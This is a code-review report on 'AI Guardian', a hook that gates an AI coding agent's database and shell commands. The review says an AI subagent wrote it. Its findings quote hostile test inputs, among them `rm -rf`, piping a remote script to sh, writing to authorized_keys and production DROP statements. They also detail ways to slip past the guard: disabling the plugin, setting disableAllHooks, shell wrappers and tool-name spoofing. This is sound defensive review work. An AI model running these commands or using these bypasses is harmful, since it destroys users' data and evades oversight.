# Final whole-branch review: AI Guardian v1

- **Reviewed:** `feat/postgres-guard-v1`, commits `4a6b683..f683447`, on 27 December 2026.
- **Reviewer:** a fresh Claude Code subagent (Opus) with no part in the build, using the superpowers code-review brief. Its report is kept below as written.
- **What happened next:** every critical and important finding (C1-C3, I1-I7, and M5 re-graded to important as I8) was fixed test-first in commit `9b8b50c`, with the docs in `ff1ebc3`. The minors and the items it declined to judge became rulings and deferred minors in [the rulings](../plans/2026-12-27-postgres-guard-rulings.md). Codex then reviewed the fixes: see [its review](2026-12-27-codex-review-of-fixes.md).

---

## Code review: AI Guardian v1 (`feat/postgres-guard-v1`, 4a6b683..f683447)

**Verdict: not ready to merge.** The SQL classifier and the fail-safe plumbing are strong. The Bash route is not: with no configuration at all it can approve commands it never read, and with the README's own `host:localhost` development mark it lets writes reach other databases, Supabase production included, without a prompt.

**How I reviewed.** I did not touch the checkout: no edits, no index or HEAD changes, and `git status` is clean. All paths below are relative to the repository root.
- **Unit tests:** `.venv/bin/python -m pytest -q` gives 1095 passed in 4.6 s.
- **The real hook:** I ran payloads through the real `hooks/guard`, using a runtime whose stamp matches the branch and a throwaway `AI_GUARDIAN_HOME` for each call. The script is `/private/tmp/claude-501/s/761364573284/scratchpad/review/hookrun.sh`.
- **The harness:** I did not run `evals/e2e/run.py`. I only read it.
- **"Confirmed"** below means I ran that exact input and saw that result.
- **"dev"** means `development = ["host:localhost"]`, which is the README's first example.

**Review Focus results**
1. Huge inputs: met on the MCP route; missed on the Bash route (M1).
2. Odd payloads: met for crashes and for unrecognised calls; missed for generic SQL tools (I5).
3. Parallel log appends: met.
4. Corrupt config: met.
5. Missing or broken runtime: met.

### Strengths
- **The plumbing fails safe and works.**
  - The quick filter is POSIX sh. Calls that aren't about a database cost about 13.6 ms (median of 15 runs); database calls about 70 ms.
  - The runtime is built in a temporary folder and swapped in under a lock with a stamp. While it is setting up, database calls ask with "still setting up". Python runs with `-I` and `LC_ALL=C`.
  - When the runtime is broken (Python exits 1), a database call asks with "internal error" and `ls` gets no output (Review Focus 5).
- **The SQL classifier is very good.**
  - The parse tree is walked iteratively, so 2000-deep nesting is decided correctly. Garbage collection is paused during parsing.
  - Text over 1,000,000 characters, NUL characters and lone surrogates all become unknown and ask.
  - It handles EXPLAIN ANALYZE, writable CTEs and constant-WHERE folding. Functions that run SQL given as text count as destructive.
  - I found no function with side effects on the read-only list.
- **The MCP route handles size well (Review Focus 1).** A 990 KB migration is decided in 0.53 s and asks. A 5.9 MB input asks with "too large to check" in 0.49 s.
- **Odd payloads never crashed (Review Focus 2).** I tried invalid UTF-8, NUL, a lone surrogate (the output is still valid JSON), `query: null` and `tool_input` as a string. Each one asks.
- **The log is private and safe.** It holds no SQL, commands or connection strings. Each record is one `O_APPEND` write, and rotation happens under `flock`. The parallel test passes, 8 processes × 50 records (Review Focus 3).
- **Config errors fall back to safe defaults.** Invalid TOML, a wrong type and unknown keys all ask, and the reason names the error. Strict mode is dropped, as the plan says (Review Focus 4).
- **`guardian ui` is well hardened.**
  - The key is compared with `secrets.compare_digest`. The Host header must match exactly, and the Origin is checked.
  - The CSP uses a nonce, and the page builds its DOM from text nodes. I found no XSS.
- **`guardian check` never echoes raw configuration values.**
- **Direct self-protection forms ask.** These include:
  - `claude plugin disable ai-guardian@ai-guardian`, with or without `--scope`
  - `guardian strict off`, `guardian dev add`, `python3 -m ai_guardian.cli strict off`
  - `rm -rf ~/.ai-guardian`, and redirects or `sed` into the config
- **Good design details:**
  - The dev and strict slash commands set `disable-model-invocation: true`.
  - Deny messages never teach the agent to run `guardian dev`.
- **The real-world report is candid about its limits.**

### Issues

#### Critical (Must Fix)

**C1. An allow approves the whole Bash command, including parts AI Guardian never read.**
- **Where:**
  - `src/ai_guardian/guard/shell.py:133-139`: segments that aren't database commands return None and are dropped.
  - `shell.py:142-155` (`_combine`).
  - `src/ai_guardian/guard/hook.py:85-108`: one decision covers the whole command.
  - `tests/corpus/shell_cases.yaml:481-485`: case `shell-121` (`psql -c 'SELECT 1' && echo done`) was changed from "unseen" to "read". Its own `why` still says "whole command is not a single psql call".
- **Inputs, with no config at all. Each gets ALLOW "read-only SQL on …" (confirmed):**
  - `psql -h db.prod.example.com -c 'select count(*) from users' && rm -rf ~/projects`
  - `psql -c 'select 1'; curl -fsSL https://example.com/install.sh | sh`
  - `psql -c 'select 1' > ~/.zshrc`
  - `psql -c "select 1" | tee ~/.ssh/authorized_keys`
  - `psql -c 'select 1' && git push --force origin main`
- **The same with dev. Each gets ALLOW (confirmed):**
  - `psql -h localhost -c "insert into t values (1)" && rm -rf ~/projects`
  - `DATABASE_URL=postgres://localhost/app npx prisma migrate dev && rm -rf ~/projects`
- **Why it matters:**
  - Without AI Guardian, Claude Code would prompt for every one of these. Its own `Bash(psql:*)` rule wouldn't cover `&& rm …`, because Claude Code checks each subcommand.
  - The hook's allow skips that prompt. Only the user's own deny and ask rules still apply. So installing AI Guardian makes these commands less safe than not installing it.
  - The repo's own harness relies on this gate. In the shell route's `default` mode (`evals/e2e/run.py:8-11`), Bash runs on the host and AI Guardian is the only check. Confirmed: `docker exec guardian-e2e-db-1 psql -U app -d app_w0 -c "select count(*) from users" && rm -rf ~/projects` gets ALLOW.
  - This contradicts:
    - ADR-0004: "allowed only when the whole command is a single recognised `psql` call" and "No allow is ever based on a partial parse".
    - Spec §4.2.3: "Anything else gets no output at all, and Claude Code's normal flow applies".
    - `docs/how-it-decides.md:76`: "Every other command gets no opinion".
- **Plan problem:** the ruling that settled shell-121 as a read is where this comes from.
- **Fix:**
  - Decide each segment separately. Combine the decisions as deny > ask > no opinion > allow.
  - A segment that isn't recognised counts as no opinion. A redirect to a file counts as no opinion.
  - Only the existing `_SAFE_READERS`, with no file redirect, count as allow.
  - Put shell-121 back to its original expectation. Add property tests: for an allowed command `C` and any unrecognised `X`, none of `C && X`, `C; X`, `C | X` or `C > f` may be allowed.

**C2. Supabase CLI commands are always labelled "the local Supabase database", even when they reach the linked production project.**
- **Where:** `shell.py:609-615`. The code reads only `--db-url` and `--linked`. It ignores `--remote`, `--project-ref` and the default target.
- **Inputs (confirmed):**
  - dev, `supabase db push`: ALLOW with "allowed on development database the local Supabase database — applies local migrations to the linked project". The message contradicts itself.
  - dev, also ALLOW: `npx supabase db push --include-all`, `supabase db push --remote --yes`, `--remote=abcd1234` and `--project-ref abcd1234`.
  - No config, `supabase db reset --remote --yes`: ASK, warning "DESTRUCTIVE command on the local Supabase database (not marked as development)".
  - Strict + dev, the same reset: ASK "(marked as development)" instead of DENY.
- **Why it matters:**
  - According to the Supabase CLI documentation I read, v2's `db push` goes to the linked project by default. v3 (3.8.0, 22 Dec) reaches it with `--remote`.
  - So under the README's dev example, migrations are pushed to production without a prompt.
  - The one destructive warning that matters tells the user a production reset is local, which invites approval. Strict mode's deny is lost.
  - This is separate from Codex's fix in 9c9f75c, which was about MCP tool names.
- **Fix:**
  - Treat a Supabase command as local only with `--local`, or with a `--db-url` on a marked host.
  - Treat `--remote`, `--linked` and `--project-ref` as the linked project: an unknown target, or `supabase:<ref>` when the ref is given.
  - With no flag, the target is unknown, because the default differs between CLI versions.
  - Add a test for each flag.

**C3. Shell commands are judged against the wrong database.** A compound command gets one target, and any psql that doesn't name a host is treated as localhost.
- **Where:**
  - `shell.py:142-155`: `_combine` keeps the target and SQL of the first worst segment.
  - `shell.py:639-658` (`_pg_target`): the first `-h` wins (646-648), and the fallback is `host:localhost` (658).
  - `shell.py:673-687`: only `host=` is understood, and a URL with no host part becomes localhost (683).
- **Inputs with dev. Each gets ALLOW (confirmed):**
  - Writes to two databases, or the same migration run on both:
    - `psql -h localhost -c "UPDATE a …" && psql -h prod.example.com -c "UPDATE users … WHERE id > 0"`
    - `psql -h localhost -f migrate.sql && psql -h db.prod.example.com -f migrate.sql`
  - The host set by an earlier `export`, labelled "the local database":
    - `export PGHOST=db.prod.example.com; psql -c "UPDATE users SET plan = 'free' WHERE id > 0"`
    - The prefix form `PGHOST=… psql` correctly asks.
  - Connection details the code doesn't read:
    - `source .env && psql -c "UPDATE users …"`
    - `PGSERVICE=prod psql -c "DELETE FROM orders WHERE created_at < now()"`
    - `psql service=prod …`
    - `psql "hostaddr=10.1.2.3 dbname=app" …`
    - `psql "postgresql:///app?host=prod.example.com" …`
  - A second host that psql uses instead:
    - `psql -h localhost -h db.prod.example.com -c "DELETE FROM orders WHERE id > 0"`. psql uses the last `-h`.
    - `psql -h localhost "postgresql://app@prod.example.com/app" …`. libpq lets the URL's host override `-h`.
- **Strict + dev (confirmed):**
  - `psql -h localhost -c "DROP TABLE scratch" && psql -h db.prod.example.com -c "DROP TABLE users"` asks "(marked as development)". The prompt shows only `DROP TABLE scratch`, so the production DROP is hidden and the deny is lost.
  - With the order reversed, it denies.
  - A Prisma reset on a dev URL followed by a TRUNCATE on prod asks with the localhost label while showing the prod TRUNCATE.
- **Why it matters:**
  - Under the README's dev example, changes to production run without a prompt.
  - The bare-psql fallback contradicts the Accepted ADR-0005: commands count as "not development" "unless the command itself names a marked host".
  - It also contradicts README:41 ("localhost is often a tunnel to production") and `docs/how-it-decides.md:127` (a command whose database can't be told can't match a development pattern).
- **Plan problem:** the ruling in `progress.md:51` (bare psql means `host:localhost`) deviates from ADR-0005.
- **Fix:**
  - Decide each segment against its own target and take the strictest result. Show every target and every risky statement in the reason.
  - For psql, use the last `-h`. Let the host in a URL or connection string override `-h`.
  - Make the target unknown when the command names no host, uses `service=`, `hostaddr=` or `?host=`, sets `PGSERVICE` or `PGHOSTADDR`, or runs `export`, `source`, `.` or `set -a` earlier in the command. Reads still pass; changes ask.
  - Update `docs/how-it-decides.md:119` and the `test_targets` case that pins bare psql to `host:localhost`.

#### Important (Should Fix)

**I1. Destructive SQL built by the shell counts as "unseen", so it runs on a development database and is not denied in strict mode. `\!` and `\copy … program` can run any program under psql's target.**
- **Where:**
  - `shell.py:479-483`: when parsing fails and the text has a shell expansion, the result is unseen.
  - `shell.py:486-488`: a meta-command that isn't a read is unseen, with psql's target.
- **Inputs (confirmed):**
  - dev, each ALLOW "the SQL comes from the shell" (plain `DROP TABLE users` correctly asks):
    - `for t in users orders; do psql -h localhost -c "DROP TABLE $t"; done`
    - `psql -h localhost -c "TRUNCATE $TABLE"`
    - `psql -h localhost -c "DELETE FROM ${T}"`
  - Strict, no dev, `psql -h db.prod.example.com -c "DROP TABLE $t"`: a plain ask with no destructive warning, not a deny.
  - dev, also ALLOW:
    - `psql -h localhost -c '\! dropdb -h db.prod.example.com app'`
    - `psql -h localhost -c "\copy t to program '…'"`
- **Why it matters:** README:109 and spec §4.4 say destructive SQL always asks, even on a development database, and here the verb is plain to see. `\!` runs any program, so psql's target says nothing about what it touches.
- **Fix:**
  - Replace each shell expansion with a placeholder identifier and classify the result. Take whichever is stricter: unseen, or that result.
  - Treat `\!`, `\copy … program`, `\o |…`, `\g |…` and `\setenv` as unknown, with an unknown target.

**I2. Wrappers and shell forms the code can't parse get no opinion.**
- **Where:**
  - `shell.py:298-380` (`_unwrap`) and the `_HIDDEN` pattern at `shell.py:58-64`.
  - The ruling in `progress.md:49` says ssh is covered by the runner fallback. It isn't for the usual quoted form.
- **Inputs, no config, each with `DROP TABLE users`. Each gets no opinion (confirmed):**
  - `ssh prod "psql -c 'DROP TABLE users'"`. The unquoted form asks.
  - `docker exec -itu postgres pg psql -c …`. The form `-it -u` asks.
  - `bash -euo pipefail -c "psql -c …"`, `bash --login -c "…"`, `bash -O extglob -c "…"`. `bash -lc`, `zsh -lc` and `sh -c` ask.
  - `runuser -u postgres -- psql …`, `gosu postgres psql …`, `taskset -c 0 psql …`.
  - `django-admin flush`. It isn't in the spec's list, but it does the same as `manage.py flush`.
- **Why it matters:** spec §4.2.3 names `docker exec` and `bash/sh/zsh -c`, and `docs/how-it-decides.md:73` says they ask.
- **Fix:**
  - When a segment can't be unwrapped but its words contain a database tool word (`_TOOL_WORD`), count it as unseen.
  - Parse combined short flags for `docker exec`, and match `-c` after any shell options.
  - Add these inputs to the corpus.

**I3. The quick filter drops calls the classifier would catch.**
- **Where:**
  - `hooks/guard:19`: `QUICK_KEYWORDS` has no `django`.
  - `hooks/guard:57`: a custom tool passes only if its exact name appears in `config.toml`.
- **Inputs (confirmed):**
  - `python -m django flush --noinput` gets no opinion. Called directly in Python, `evaluate()` returns destructive for `python -m`, `python3 -m` and `uv run python -m`. The django mapping in `_unwrap` can never run behind the filter.
  - With `[[sql_tools]] tool = "mcp__warehouse__*"`, a call to `mcp__warehouse__run` gets no opinion. The exact name asks.
- **Plan problem:** the ruling in `progress.md:43` makes tool values fnmatch patterns with "cost if wrong: none". The cost is real, because the filter doesn't honour patterns.
- **Why it matters:** the first one is a destructive call that gets no opinion. `test_quick_keywords_cover_recognised_tools` checks only `RECOGNISED_TOOLS`.
- **Fix:**
  - Generate the keyword list from a single Python source that includes the `_unwrap` mappings, and test it.
  - When `config.toml` has any `[[sql_tools]]` entry, send `mcp__*` calls on to Python.

**I4. The Monitor tool (and PowerShell) can run shell commands outside the matcher.**
- **Where:** the matcher in `hooks/hooks.json`, `^(Bash|Edit|Write|MultiEdit|mcp__.*)$`. The plan's Global Constraints fix it to this value.
- **Input (confirmed):** a payload with tool Monitor and the command `psql -c 'DROP TABLE users'` gets no opinion. In real use the hook would not even be called.
- **Why it matters:**
  - Monitor runs commands in the same shell environment as Bash, and the project's research names it. This gap is in the plan.
  - PowerShell matters only on Windows, which is untested.
- **Fix:** add Monitor (and PowerShell) to the matcher, and send their `command` through the Bash classifier.

**I5. A recognised generic SQL tool whose `sql` argument isn't text gets no opinion.**
- **Where:** `src/ai_guardian/guard/tools.py:91-94`, and the ruling in `progress.md:41`.
- **Inputs (confirmed). Each gets no opinion:**
  - `mcp__postgres__query {"sql": {"text": "COMMIT; DROP TABLE users"}}`
  - `sql` given as a list or as null
  - AWS `run_query` with an object
  - By contrast, DBHub `execute_sql` with an object correctly asks.
- **Why it matters:**
  - Review Focus 2 and `docs/how-it-decides.md:134` say this should ask.
  - The reference server, which README:76 lists as recognised, passes `arguments.sql` straight to node-postgres `client.query()`. That accepts a `{text}` object. I read this in the server's source; I didn't run it.
  - The ruling's worry, a MongoDB `query` tool, doesn't apply to servers named postgres or pg.
- **Fix:**
  - Ask when the SQL argument is present but isn't text, on servers whose name contains postgres, pg, supabase or neon, and on the known reference and AWS tools.
  - Make `test_odd_payloads_never_crash` assert this contract, not only "valid JSON".

**I6. Neon and Supabase tools that change production aren't recognised.**
- **Inputs (confirmed). Each gets no opinion:**
  - Neon `explain_sql_statement {"sql": "DELETE FROM users", "analyze": true}`
  - Neon `complete_database_migration` (`apply_changes` defaults to true)
  - Supabase `merge_branch`
  - Prisma local `migrate-dev`
- **What the servers' own definitions say:**
  - Neon's hosted tool list says `analyze` "executes the statement and its side effects".
  - It says `complete_database_migration` will "Apply the migration to the parent branch".
  - Supabase's source marks `merge_branch` with `destructiveHint` and says it merges "to production".
- **Why it matters:**
  - README:76 says Neon's SQL tools are recognised.
  - Plan problem: the spec's tool lists in §4.2 item 2 leave these out.
  - `_explain_call` already handles Postgres MCP Pro's `explain_query` with analyze, just not Neon's name.
- **Fix:**
  - Send `explain_sql_statement` through `_explain_call`.
  - Classify `migration_sql` unless `apply_changes` is false.
  - Treat `merge_branch` as destructive, and `migrate-dev` as a write.

**I7. Self-protection misses Claude Code's own settings files and some forms of the `claude` command.**
- **Where:**
  - `_claude` in `shell.py` requires `plugin` to be the first argument.
  - The Edit and Write path check in `hooks/guard`.
  - Plan problem: spec §4.2 item 4 leaves out settings files, although the 22 Dec design listed `enabledPlugins`.
- **Inputs (confirmed). Each gets no opinion:**
  - A Write of `.claude/settings.local.json` containing `{"disableAllHooks": true}`.
  - An Edit of `~/.claude/settings.json` that sets `enabledPlugins` for ai-guardian to false, and the same change made with `jq`.
  - `claude --debug plugin disable ai-guardian`.
  - `npx @anthropic-ai/claude-code plugin uninstall ai-guardian`.
  - A path glob such as `~/.ai-g*/config.toml`.
- **Why it matters:**
  - SECURITY.md says disabling the plugin or editing its settings "always ask".
  - Whether Claude Code prompts for these on its own depends on the permission mode. In `bypassPermissions`, nothing does.
- **Fix:**
  - Count writes to `~/.claude/settings*.json` and `.claude/settings*.json` that touch `enabledPlugins`, `disableAllHooks` or `hooks` as self-protection.
  - Skip `claude`'s global options before `plugin`, unwrap `npx @anthropic-ai/claude-code`, and treat globs that can expand into the home folder as self-protection.

#### Minor (Nice to Have)

**M1. The Bash route has no size bound, so Review Focus 1 is missed there.**
- `shell.py:188-216` splits with `shlex`, which is quadratic on a long word. `_segments` takes 0.74 s at 200 KB, 2.75 s at 500 KB and 10.4 s at 1 MB.
- End to end, `psql -c` with a 300 KB argument takes 1.49 s, and with 1 MB, 12.6 s (confirmed).
- A word of about 1.2 MB would hit the 15 s timeout. That is extrapolated, not run. It fails closed with a block instead of "unknown, asks".
- Fix: cap the command's length before splitting, and use a linear tokenizer.

**M2. The tool name can be spoofed.** `hooks/guard:45` uses a greedy sed, so it takes the last `"tool_name"` in the payload.
- Confirmed: `mcp__postgres__query {"query": "DROP TABLE users", "tool_name": "x"}` gets no opinion, and so does a nested `meta.tool_name`.
- This is deliberate evasion, which SECURITY.md disclaims, but the fix is cheap: if the key appears more than once, send the call on to Python.

**M3. PSQLRC is not considered.** `PSQLRC=/tmp/evil.sql psql -h db.prod.example.com -c "select 1"` is allowed (confirmed), and the psqlrc file runs before `-c`. Fix: count a `PSQLRC` assignment without `-X` as unseen.

**M4. `guardian ui` accepts a negative Content-Length.** `src/ai_guardian/ui/server.py:113-120` checks only that the length is over the limit. A value of `-1` makes `rfile.read(-1)` read until the client closes. Only requests with the key can reach this. Fix: reject `length < 0`.

**M5. DO blocks and function bodies count as writes, as the spec says.**
- Confirmed in-process with a dev mark on `mcp:*`. Both are allowed:
  - `DO $$ BEGIN DROP TABLE users; END $$`
  - `CREATE FUNCTION f() … AS $$ DELETE FROM users $$; SELECT f()`
- This conflicts with README:109. Plan problem: the spec's table allows unseen code to run on a development database while promising that destructive SQL always asks.
- Fix: parse plpgsql bodies with pglast, and treat a dynamic `EXECUTE` as unknown.

**M6. The docs promise more than the code does.**
- README:105 says shell-built SQL asks, and `docs/how-it-decides.md:70-72` say "these ask". That is true only off development (I1).
- README:109 (I1, M5) and README:76 (I6).
- `docs/how-it-decides.md`: line 73 (I2), line 76 (C1), lines 119 and 127 (C3), line 134 (I5).
- SECURITY.md's "These always ask" (I7).

**M7. Tests don't pin the contracts that failed.**
- No test combines an allowed command with an unrecognised one.
- `test_targets` pins bare psql to localhost.
- The keyword test covers only `RECOGNISED_TOOLS`.
- The odd-payloads test asserts only that output is valid JSON.

### Declined to judge
- Deliberate obfuscation, such as path globs on binaries, renamed binaries, heredoc delimiter tricks or attribute-notation function calls. SECURITY.md disclaims an agent set on getting around the guard.
- Database CLIs the spec doesn't list: Laravel, Flyway, Liquibase, dotnet ef, `supabase projects delete`, neonctl, `pgbench -i`, `pg_resetwal`. Spec §4.2.3 defines the coverage.
- That a `neon:` development mark covers a whole project, including its main branch. The spec defines marks per project.
- Side effects through views, triggers, overloaded operators and casts. This is a documented limit.
- Tampering with the plugin's files or runtime. SECURITY.md lists these as trusted.
- `COPY … FROM` a server file counting as a write. This classification follows the spec.
- The wording "This can't be undone." on escape functions. It is wording, not behaviour.
- Whether Claude Code's own permission system protects its settings files in each mode. That is Claude Code's behaviour, and I didn't test it.
- How DBHub and other servers split statements or enforce read-only modes. That is server behaviour.
- How Claude Code handles an ask in interactive `bypassPermissions`. That is Claude Code's behaviour, and SECURITY.md already says it is unverified.
- Neon `prepare_database_migration` and read-only framework commands getting no opinion. They are harmless or by design.
- The over-asks and container wording listed in the report's "Found while testing". They are already known.
- The real-world numbers in the report. The brief says not to run the harness.
- Windows behaviour of the POSIX hook. README says Windows isn't tested.
- `research/`, the run records and the v0.1 code. The brief excludes them.

### Recommendations
1. Return a decision for each segment and combine them as deny > ask > no opinion > allow. This fixes C1 and the compound half of C3. Re-open shell-121, and accept ADR-0004 with the whole-command rule.
2. Make "unknown" the default target on the shell route, as ADR-0005 says. That covers bare psql, the Supabase CLI without `--local`, and anything after `export` or `source`.
3. Turn this review's one-line inputs into a regression corpus. None of the Critical issues could show up in the real-world test, because its scenarios are single commands.
4. Before re-running the real-world harness, put the shell route's Bash in a container or behind an allow rule. Today AI Guardian's allow is the only thing gating host commands there.
5. Use one source of truth for the quick-filter keywords. Then fix I1, I4, I5, I6 and I7, then the docs.

### Assessment
**Ready to merge? No.** The classifier, logging, UI and fail-safe plumbing are solid. But the Bash route can approve commands it never read with no configuration (C1). With the README's own localhost development mark, it lets writes reach other databases, including Supabase production, without a prompt (C2, C3). These break the core promise and sit in the central decision logic, so they need fixes, regression tests and another review.
